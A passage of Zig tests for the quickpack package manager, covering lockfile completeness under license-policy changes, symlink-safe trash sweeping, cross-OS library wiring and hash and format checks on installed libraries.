        \\    source: path
        \\    path: pkg_extra
        \\
    ;
    const yaml_strict_2_after_remove =
        \\package:
        \\  name: p19_app
        \\  version: 0.1.0
        \\libs:
        \\  pkg_gpl:
        \\    source: path
        \\    path: pkg_gpl
        \\  pkg_mit:
        \\    source: path
        \\    path: pkg_mit
        \\
    ;

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(orig_cwd.ptr);

    // 1. Full install with allow_copyleft: true produces a complete lock.
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = yaml_allow_3 });
    var m_allow = try manifest.Manifest.parseFromYaml(alloc, yaml_allow_3);
    defer m_allow.deinit();
    const inputs_allow = try resolution.prepare(&m_allow);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    _ = try fetcher.installTransactional(alloc, io, &m_allow, &lf, &.{}, "cpu", .{
        .target_triple = triple,
        .inputs_digest = inputs_allow,
    });
    try std.testing.expect(lf.findSection(sec_key).?.resolution != null);
    _ = try resolution.checkFingerprint(&lf, &m_allow, triple, null, "qpk");

    // 2. Control: filtered install of pkg_mit with UNCHANGED policy keeps lock complete.
    _ = try fetcher.installTransactional(alloc, io, &m_allow, &lf, &.{"pkg_mit"}, "cpu", .{
        .target_triple = triple,
        .inputs_digest = inputs_allow,
    });
    try std.testing.expect(lf.findSection(sec_key).?.resolution != null);
    _ = try resolution.checkFingerprint(&lf, &m_allow, triple, null, "qpk");

    // 3. P19 filtered install probe: tighten policy to allow_copyleft: false and run filtered install of pkg_mit.
    //    Retained sibling pkg_gpl was never re-checked under the new policy, so resolution MUST stay null
    //    and --frozen (checkFingerprint) MUST refuse with IncompleteResolution.
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = yaml_strict_3 });
    var m_strict = try manifest.Manifest.parseFromYaml(alloc, yaml_strict_3);
    defer m_strict.deinit();
    const inputs_strict = try resolution.prepare(&m_strict);
    _ = try fetcher.installTransactional(alloc, io, &m_strict, &lf, &.{"pkg_mit"}, "cpu", .{
        .target_triple = triple,
        .inputs_digest = inputs_strict,
    });
    try std.testing.expect(lf.findSection(sec_key).?.resolution == null);
    try std.testing.expectError(
        error.IncompleteResolution,
        resolution.checkFingerprint(&lf, &m_strict, triple, null, "qpk"),
    );

    // Control: a full install under the stricter policy refreshes all root digests and completes the lock.
    _ = try fetcher.installTransactional(alloc, io, &m_strict, &lf, &.{}, "cpu", .{
        .target_triple = triple,
        .inputs_digest = inputs_strict,
    });
    try std.testing.expect(lf.findSection(sec_key).?.resolution != null);
    _ = try resolution.checkFingerprint(&lf, &m_strict, triple, null, "qpk");

    // 4. P19 qpk remove probe: re-establish complete lock under allow_copyleft: true, then drop
    //    `licenses:` (default allow_copyleft = false) and remove pkg_extra; retained roots MUST
    //    fail requestDigest match so resolution stays null and --frozen refuses.
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = yaml_allow_3 });
    _ = try fetcher.installTransactional(alloc, io, &m_allow, &lf, &.{}, "cpu", .{
        .target_triple = triple,
        .inputs_digest = inputs_allow,
    });
    try std.testing.expect(lf.findSection(sec_key).?.resolution != null);

    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = yaml_strict_2_after_remove });
    var m_after_rm = try manifest.Manifest.parseFromYaml(alloc, yaml_strict_2_after_remove);
    defer m_after_rm.deinit();
    const inputs_rm = try resolution.prepare(&m_after_rm);
    _ = try fetcher.installTransactional(alloc, io, &m_after_rm, &lf, &.{}, "cpu", .{
        .target_triple = triple,
        .inputs_digest = inputs_rm,
        .remove_root = "pkg_extra",
    });
    try std.testing.expect(lf.findSection(sec_key).?.resolution == null);
    try std.testing.expectError(
        error.IncompleteResolution,
        resolution.checkFingerprint(&lf, &m_after_rm, triple, null, "qpk"),
    );
}

test "qpk publication class (T12): sweepTrash deletes only .trash-* (including mode-000 subdirs without following symlinks)" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();

    var arena = std.heap.ArenaAllocator.init(alloc);
    defer arena.deinit();
    const a = arena.allocator();

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    const hist = try std.fmt.allocPrint(a, "{s}/.qpk-history", .{root});
    const outside = try std.fmt.allocPrint(a, "{s}/outside-keep", .{root});

    // Plant non-trash entries that MUST survive: qpk-XXXXXX/store/.qpk-lock, pending, journal, .qpk-other.
    try cwd.createDirPath(io, try std.fmt.allocPrint(a, "{s}/qpk-abc123/store", .{hist}));
    try cwd.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/qpk-abc123/store/.qpk-lock", .{hist}), .data = "lock\n" });
    try cwd.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/pending", .{hist}), .data = "p\n" });
    try cwd.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/journal", .{hist}), .data = "j\n" });
    try cwd.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/.qpk-other", .{hist}), .data = "o\n" });

    // Plant an external directory with mode 0500 and a secret file, symlinked from inside `.trash-dir`.
    try cwd.createDirPath(io, outside);
    const outside_secret = try std.fmt.allocPrint(a, "{s}/secret.txt", .{outside});
    try cwd.writeFile(io, .{ .sub_path = outside_secret, .data = "must-survive\n" });
    try fsopen.chmodDirPath(alloc, outside, 0o500);
    defer fsopen.chmodDirPath(alloc, outside, 0o755) catch {};

    // Plant `.trash-dir` containing a nested mode-000 directory, a mode-0500 directory, and a symlink to `outside`.
    const trash_dir = try std.fmt.allocPrint(a, "{s}/.trash-dir001", .{hist});
    const nested_500 = try std.fmt.allocPrint(a, "{s}/sub500", .{trash_dir});
    const nested_000 = try std.fmt.allocPrint(a, "{s}/sub000", .{nested_500});
    try cwd.createDirPath(io, nested_000);
    try cwd.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/deep.txt", .{nested_000}), .data = "x\n" });
    const link_in_trash = try std.fmt.allocPrintSentinel(a, "{s}/ext-link", .{trash_dir}, 0);
    const outside_z = try a.dupeSentinel(u8, outside, 0);
    try fsopen.createSymlinkAtZ(fsopen.CWD, outside_z, link_in_trash);

    // Plant a direct symlink `.trash-link01` (as left by crash:pin-staged).
    const trash_link = try std.fmt.allocPrintSentinel(a, "{s}/.trash-link01", .{hist}, 0);
    try fsopen.createSymlinkAtZ(fsopen.CWD, outside_z, trash_link);

    // Lock nested directories to 000 and 0500 after populating.
    try fsopen.chmodDirPath(alloc, nested_000, 0o000);
    try fsopen.chmodDirPath(alloc, nested_500, 0o500);

    var hdir = try fsopen.openDir(alloc, fsopen.CWD, hist, .{ .source = .project, .max_bytes = 0 });
    defer hdir.close();
    const removed = try activation.sweepTrash(alloc, hdir.fd);
    try std.testing.expectEqual(@as(usize, 2), removed);

    // Both `.trash-*` entries are gone.
    try std.testing.expect((try fsopen.statAnyOptional(alloc, hdir.fd, ".trash-dir001", .{ .source = .walk, .max_bytes = 0 })) == null);
    try std.testing.expect((try fsopen.statAnyOptional(alloc, hdir.fd, ".trash-link01", .{ .source = .walk, .max_bytes = 0 })) == null);

    // Every non-trash entry survived.
    try std.testing.expect((try fsopen.statOptional(alloc, hdir.fd, "qpk-abc123/store/.qpk-lock", .{ .source = .project, .max_bytes = 0 }, .file)) != null);
    try std.testing.expect((try fsopen.statOptional(alloc, hdir.fd, "pending", .{ .source = .walk, .max_bytes = 0 }, .file)) != null);
    try std.testing.expect((try fsopen.statOptional(alloc, hdir.fd, "journal", .{ .source = .walk, .max_bytes = 0 }, .file)) != null);
    try std.testing.expect((try fsopen.statOptional(alloc, hdir.fd, ".qpk-other", .{ .source = .walk, .max_bytes = 0 }, .file)) != null);

    // External symlink target was neither deleted nor chmod'd.
    const out_st = try fsopen.statNoFollow(alloc, fsopen.CWD, outside);
    try std.testing.expectEqual(@as(u32, 0o500), out_st.mode & 0o777);
    const secret_bytes = try fsopen.readAlloc(alloc, fsopen.CWD, outside_secret, .{ .source = .project, .max_bytes = 64 });
    defer alloc.free(secret_bytes);
    try std.testing.expectEqualStrings("must-survive\n", secret_bytes);
}

test "qpk publication class (T13 & setCurrent): clearProject edge cases and setCurrent temp cleanup" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const old_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(old_cwd);
    const old_cwd_z = try alloc.dupeSentinel(u8, old_cwd, 0);
    defer alloc.free(old_cwd_z);
    const tmp_abs = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(tmp_abs);
    const tmp_abs_z = try alloc.dupeSentinel(u8, tmp_abs, 0);
    defer alloc.free(tmp_abs_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(tmp_abs_z.ptr));
    defer _ = std.c.chdir(old_cwd_z.ptr);

    // 1. clearProject with `.quickpack` and NO `.qpk-history` succeeds and removes `.quickpack`.
    try cwd.createDirPath(io, ".quickpack/sub");
    try cwd.writeFile(io, .{ .sub_path = ".quickpack/sub/f.txt", .data = "hi\n" });
    var held = try project_lock.acquireWrite(alloc, fsopen.CWD, fetcher.HISTORY_DIR, fetcher.HISTORY_DIR);
    defer held.release();
    try activation.Generation.clearProject(alloc, io, fetcher.pkg_journal_cfg);
    try std.testing.expect((try fsopen.statAnyOptional(alloc, fsopen.CWD, ".quickpack", .{ .source = .project, .max_bytes = 0 })) == null);

    // 2. clearProject with NO `.quickpack` succeeds.
    try activation.Generation.clearProject(alloc, io, fetcher.pkg_journal_cfg);

    // 3. setCurrent refuses directory at `<home>/current` without leaving `.qpk-tmp-*` leftovers.
    const home = try std.fmt.allocPrint(alloc, "{s}/home", .{tmp_abs});
    defer alloc.free(home);
    const cur_dir = try std.fmt.allocPrint(alloc, "{s}/current", .{home});
    defer alloc.free(cur_dir);
    try cwd.createDirPath(io, cur_dir);
    const bad_res = activation.setCurrent(alloc, home, "/some/v1");
    try std.testing.expectEqual(activation.Generation.Outcome.not_started, bad_res.outcome);
    try std.testing.expectEqual(error.DestinationNotSymlink, bad_res.err.?);

    var hdir = try fsopen.openDir(alloc, fsopen.CWD, home, .{ .source = .typed, .max_bytes = 0 });
    defer hdir.close();
    var it = try fsopen.iterate(alloc, hdir.fd);
    defer it.deinit();
    while (try it.next()) |ent| {
        try std.testing.expect(!std.mem.startsWith(u8, ent.name, ".qpk-tmp-"));
    }
}

test "#1315: cross-OS install, wiring, runtimeLibraries, verify, and qpk run use target OS never host" {
    const approval = @import("approval.zig");
    const runner = @import("runner.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    const macho_printf = "printf '\\317\\372\\355\\376\\014\\000\\000\\001\\000\\000\\000\\000\\006\\000\\000\\000'";
    const elf_printf = "printf '\\177ELF\\002\\001\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\003\\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null";

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    const Case = struct {
        label: []const u8,
        backend: []const u8,
        target_os: []const u8,
        arch: []const u8,
        lib_stem: []const u8,
        want_suffix: []const u8,
        good_printf: []const u8,
        wrong_printf: []const u8,
        device_yaml: []const u8,
    };
    const cases = [_]Case{
        .{
            .label = "macos_target",
            .backend = "metal",
            .target_os = "macos",
            .arch = "arm64",
            .lib_stem = "libquickmetal",
            .want_suffix = ".dylib",
            .good_printf = macho_printf,
            .wrong_printf = elf_printf,
            .device_yaml = "schema_version: 1\ndevice_id: apple-m4-test\nvendor: apple\nos: macos\narch: arm64\ngpu_family: apple9\nendpoints: [metal, cpu]\n",
        },
        .{
            .label = "linux_target",
            .backend = "cuda",
            .target_os = "linux",
            .arch = "x86_64",
            .lib_stem = "libquickcuda",
            .want_suffix = ".so",
            .good_printf = elf_printf,
            .wrong_printf = macho_printf,
            .device_yaml = "schema_version: 1\ndevice_id: nvidia-sm86-test\nvendor: nvidia\nos: linux\narch: x86_64\ngpu_family: sm86\nendpoints: [cuda, cpu]\n",
        },
    };

    for (cases) |c| {
        var tmp = std.testing.tmpDir(.{});
        defer tmp.cleanup();
        const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
        defer alloc.free(root_rel);
        const proj_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
        defer alloc.free(proj_dir);
        const proj_dir_z = try alloc.dupeSentinel(u8, proj_dir, 0);
        defer alloc.free(proj_dir_z);

        const pkg_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: xos_be
            \\  version: 0.1.0
            \\  license: MIT
            \\entrypoints:
            \\  {s}:
            \\    library: zig-out/lib/{s}{{ext}}
            \\    symbol: qs_backend_plugin_init_v3
            \\    build: mkdir -p zig-out/lib && ({s}) > zig-out/lib/{s}{s}
            \\
        , .{ c.backend, c.lib_stem, c.good_printf, c.lib_stem, c.want_suffix });
        defer alloc.free(pkg_yaml);

        const bad_pkg_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: xos_be_bad
            \\  version: 0.1.0
            \\  license: MIT
            \\entrypoints:
            \\  {s}:
            \\    library: zig-out/lib/{s}{{ext}}
            \\    symbol: qs_backend_plugin_init_v3
            \\    build: mkdir -p zig-out/lib && ({s}) > zig-out/lib/{s}{s}
            \\
        , .{ c.backend, c.lib_stem, c.wrong_printf, c.lib_stem, c.want_suffix });
        defer alloc.free(bad_pkg_yaml);

        const consumer_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: xos-{s}
            \\  version: 0.1.0
            \\scripts:
            \\  dump: 'env | sort > dump.env'
            \\backends:
            \\  xos_be:
            \\    source: path
            \\    path: ./dep_src
            \\
        , .{c.label});
        defer alloc.free(consumer_yaml);

        try tmp.dir.createDirPath(io, "dep_src");
        try tmp.dir.createDirPath(io, "bad_src");
        try tmp.dir.createDirPath(io, "qpk_home");
        try tmp.dir.writeFile(io, .{ .sub_path = "dep_src/quickpack.yaml", .data = pkg_yaml });
        try tmp.dir.writeFile(io, .{ .sub_path = "dep_src/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
        try tmp.dir.writeFile(io, .{ .sub_path = "bad_src/quickpack.yaml", .data = bad_pkg_yaml });
        try tmp.dir.writeFile(io, .{ .sub_path = "bad_src/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
        try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = consumer_yaml });
        try tmp.dir.writeFile(io, .{ .sub_path = "device.yaml", .data = c.device_yaml });

        try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_dir_z.ptr));
        defer _ = std.c.chdir(orig_cwd_z.ptr);

        const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{proj_dir});
        defer alloc.free(qpk_home);
        const triple = manifest.TargetTriple{ .backend = c.backend, .os = c.target_os, .arch = c.arch };

        var m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
        defer m.deinit();

        // Approve and transactionally install for target OS (independent of host OS).
        var req: approval.Request = .{ .name = "xos_be" };
        var pre_lf = manifest.Lockfile.init(alloc);
        defer pre_lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &pre_lf, &.{}, c.backend, .{
            .target_triple = triple,
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        try std.testing.expect(req.digest != null);
        try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);

        var post_lf = manifest.Lockfile.init(alloc);
        defer post_lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &post_lf, &.{}, c.backend, .{
            .target_triple = triple,
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });

        // 1. Flat wired backend library must have the target OS suffix, not the host suffix.
        const wired_rel = try std.fmt.allocPrint(alloc, ".quickpack/backends/{s}{s}", .{ c.lib_stem, c.want_suffix });
        defer alloc.free(wired_rel);
        _ = try std.Io.Dir.cwd().statFile(io, wired_rel, .{});

        // 2. Lock section verify + runtimeLibrariesForSection (write mode from empty flat dir + read mode)
        // must wire and verify the target section's OS suffix (kills N4 if target OS is forced to host/macos).
        const lock_txt = try std.Io.Dir.cwd().readFileAlloc(io, "quickpack.lock", alloc, .limited(256 * 1024));
        defer alloc.free(lock_txt);
        var lf = try manifest.Lockfile.decodeForReader(alloc, lock_txt);
        defer lf.deinit();
        const sec = lf.sectionFor(triple) orelse return error.TestUnexpectedResult;
        try std.Io.Dir.cwd().deleteFile(io, wired_rel);
        try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, wired_rel, .{}));
        try fetcher.runtimeLibrariesForSection(alloc, ".quickpack", sec, io);
        _ = try std.Io.Dir.cwd().statFile(io, wired_rel, .{});
        try fetcher.runtimeLibrariesForSection(alloc, ".quickpack", sec, null);

        // 2b. `runtimeLibrariesForSectionCmd` (`qpk verify` path) must verify the target-OS library
        // and fail closed with `HashMismatch` if the wired library is tampered (kills mutant at 5813).
        try fetcher.runtimeLibrariesForSectionCmd(alloc, ".quickpack", sec, "qpk verify");
        const orig_wired = try std.Io.Dir.cwd().readFileAlloc(io, wired_rel, alloc, .limited(64 * 1024));
        defer alloc.free(orig_wired);
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = wired_rel, .data = "tampered-bytes" });
        try std.testing.expectError(
            error.HashMismatch,
            fetcher.runtimeLibrariesForSectionCmd(alloc, ".quickpack", sec, "qpk verify"),
        );
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = wired_rel, .data = orig_wired });

        // 3. `qpk run` exports QPK_ENTRY_XOS_BE_LIB with the target OS suffix.
        const BaseEnvPtr = @typeInfo(@TypeOf(runner.runScriptWithOverrides)).@"fn".param_types[2].?;
        var env = std.meta.Child(BaseEnvPtr).init(alloc);
        defer env.deinit();
        try env.put("HOME", qpk_home);
        const rc = try runner.runScriptWithOverrides(alloc, io, &env, .{ .home = .{ .quickpack_home = qpk_home } }, &m, "dump", &.{}, c.backend, "device.yaml");
        try std.testing.expectEqual(@as(u8, 0), rc);
        const dump = try std.Io.Dir.cwd().readFileAlloc(io, "dump.env", alloc, .limited(256 * 1024));
        defer alloc.free(dump);
        const want_env = try std.fmt.allocPrint(alloc, "zig-out/lib/{s}{s}", .{ c.lib_stem, c.want_suffix });
        defer alloc.free(want_env);
        try std.testing.expect(std.mem.indexOf(u8, dump, want_env) != null);

        // 4. Wrong-OS binary format (ELF for macos target or Mach-O for linux target) must fail SecurityScanFailed.
        const bad_consumer_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: xos-bad-{s}
            \\  version: 0.1.0
            \\backends:
            \\  xos_be_bad:
            \\    source: path
            \\    path: ./bad_src
            \\
        , .{c.label});
        defer alloc.free(bad_consumer_yaml);
        var bad_m = try manifest.Manifest.parseFromYaml(alloc, bad_consumer_yaml);
        defer bad_m.deinit();
        const bad_dep = bad_m.findDepConst("xos_be_bad").?;

        var bad_req: approval.Request = .{ .name = "xos_be_bad" };
        var pre_bad = try fetcher.installDepWithOptions(alloc, io, bad_dep, c.backend, .{
            .target_triple = triple,
            .store_root = ".bad_store",
            .run_builds = false,
            .request = &bad_req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer pre_bad.deinit(alloc);
        try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, bad_req.digest.?, true);
        try std.testing.expectError(
            fetcher.FetchError.SecurityScanFailed,
            fetcher.installDepWithOptions(alloc, io, bad_dep, c.backend, .{
                .target_triple = triple,
                .store_root = ".bad_store",
                .run_builds = true,
                .enforce_approval = true,
                .home_env = .{ .quickpack_home = qpk_home },
            }),
        );
    }
}

test "#1315: unrelated overlay or consumer endpoint does not turn heuristic adapter library into required output" {
    const approval = @import("approval.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_rel);
    const proj_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
    defer alloc.free(proj_dir);
    const proj_dir_z = try alloc.dupeSentinel(u8, proj_dir, 0);
    defer alloc.free(proj_dir_z);

    try tmp.dir.createDirPath(io, "zig_dep");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "zig_dep/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "zig_dep/build.zig", .data = "pub fn build(_: anytype) void {}\n" });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{proj_dir});
    defer alloc.free(qpk_home);
    const triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" };

    // Case 1: overlay declares `entrypoints.cuda` (unrelated to active `metal`) + `build: true`.
    // The heuristic `default` library guess must NOT become mandatory on `metal`.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: nit2-unrelated
            \\  version: 0.1.0
            \\libs:
            \\  zpkg:
            \\    source: path
            \\    path: ./zig_dep
            \\    adapter:
            \\      build: "true"
            \\      entrypoints:
            \\        cuda:
            \\          library: zig-out/lib/libzpkg_cuda.so
            \\          build: "true"
            \\
        );
        defer m.deinit();
        const dep = m.findDepConst("zpkg").?;
        var req: approval.Request = .{ .name = "zpkg" };
        var pre = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = ".store_unrel",
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer pre.deinit(alloc);
        try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);
        var built = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = ".store_unrel",
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer built.deinit(alloc);
    }

    // Case 2: overlay explicitly declares `library:` -> missing output MUST fail SecurityScanFailed.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: nit2-explicit
            \\  version: 0.1.0
            \\libs:
            \\  zpkg2:
            \\    source: path
            \\    path: ./zig_dep
            \\    adapter:
            \\      build: "true"
            \\      library: zig-out/lib/libexplicit{ext}
            \\
        );
        defer m.deinit();
        const dep = m.findDepConst("zpkg2").?;
        var req: approval.Request = .{ .name = "zpkg2" };
        var pre = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = ".store_expl",
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer pre.deinit(alloc);
        try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);
        try std.testing.expectError(
            fetcher.FetchError.SecurityScanFailed,
            fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
                .target_triple = triple,
                .store_root = ".store_expl",
                .run_builds = true,
                .enforce_approval = true,
                .home_env = .{ .quickpack_home = qpk_home },
            }),
        );
    }
}

test "#1315: transactional install wires Linux kernel and backend .so using target OS while standalone never writes flat dirs (kills N2)" {
    const approval = @import("approval.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    const elf_printf = "printf '\\177ELF\\002\\001\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\003\\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null";

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_rel);
    const proj_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
    defer alloc.free(proj_dir);
    const proj_dir_z = try alloc.dupeSentinel(u8, proj_dir, 0);
    defer alloc.free(proj_dir_z);

    try tmp.dir.createDirPath(io, "ksrc");
    try tmp.dir.createDirPath(io, "bsrc");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "ksrc/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "bsrc/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    const ksrc_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: linux_kern
        \\  version: 0.1.0
        \\  kind: kernel
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: liblinux_kern{{ext}}
        \\    symbol: kern_ping
        \\    build: ({s}) > liblinux_kern.so
        \\
    , .{elf_printf});
    defer alloc.free(ksrc_yaml);
    const bsrc_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: linux_be
        \\  version: 0.1.0
        \\  kind: backend
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: libquickcuda{{ext}}
        \\    symbol: qs_backend_plugin_init_v3
        \\    build: ({s}) > libquickcuda.so
        \\
    , .{elf_printf});
    defer alloc.free(bsrc_yaml);
    try tmp.dir.writeFile(io, .{ .sub_path = "ksrc/quickpack.yaml", .data = ksrc_yaml });
    try tmp.dir.writeFile(io, .{ .sub_path = "bsrc/quickpack.yaml", .data = bsrc_yaml });

    const consumer_yaml =
        \\package:
        \\  name: transactional-n2
        \\  version: 0.1.0
        \\kernels:
        \\  linux_kern:
        \\    source: path
        \\    path: ./ksrc
        \\backends:
        \\  linux_be:
        \\    source: path
        \\    path: ./bsrc
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = consumer_yaml });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{proj_dir});
    defer alloc.free(qpk_home);
    const linux_triple = manifest.TargetTriple{ .backend = "cuda", .os = "linux", .arch = "x86_64" };

    var m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer m.deinit();

    // Approve both packages via transactional request path, then install transactionally:
    // flat `.quickpack/plugins/liblinux_kern.so` and `.quickpack/backends/libquickcuda.so`
    // must be wired using `target_triple.os` (even when running on macOS).
    for ([_][]const u8{ "linux_kern", "linux_be" }) |dep_name| {
        var req: approval.Request = .{ .name = dep_name };
        var pre_lf = manifest.Lockfile.init(alloc);
        defer pre_lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &pre_lf, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        try std.testing.expect(req.digest != null);
    }

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cuda", .{
        .target_triple = linux_triple,
        .run_builds = true,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    _ = try std.Io.Dir.cwd().statFile(io, ".quickpack/plugins/liblinux_kern.so", .{});
    _ = try std.Io.Dir.cwd().statFile(io, ".quickpack/backends/libquickcuda.so", .{});

    // Standalone `installDepWithOptions` never writes flat `plugins/` or `backends/` copies.
    const standalone_cases = [_]struct { name: []const u8, flat: []const u8 }{
        .{ .name = "linux_kern", .flat = ".store_n2/plugins/liblinux_kern.so" },
        .{ .name = "linux_be", .flat = ".store_n2/backends/libquickcuda.so" },
    };
    for (standalone_cases) |c| {
        const dep = m.findDepConst(c.name).?;
        var req: approval.Request = .{ .name = c.name };
        var pre = try fetcher.installDepWithOptions(alloc, io, dep, "cuda", .{
            .target_triple = linux_triple,
            .store_root = ".store_n2_req",
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer pre.deinit(alloc);
        try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);
        var built = try fetcher.installDepWithOptions(alloc, io, dep, "cuda", .{
            .target_triple = linux_triple,
            .store_root = ".store_n2",
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer built.deinit(alloc);
        try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, c.flat, .{}));
    }
}

test "#53: failed standalone reinstall preserves prior install tree on mid-way and commit failure" {
    const approval = @import("approval.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
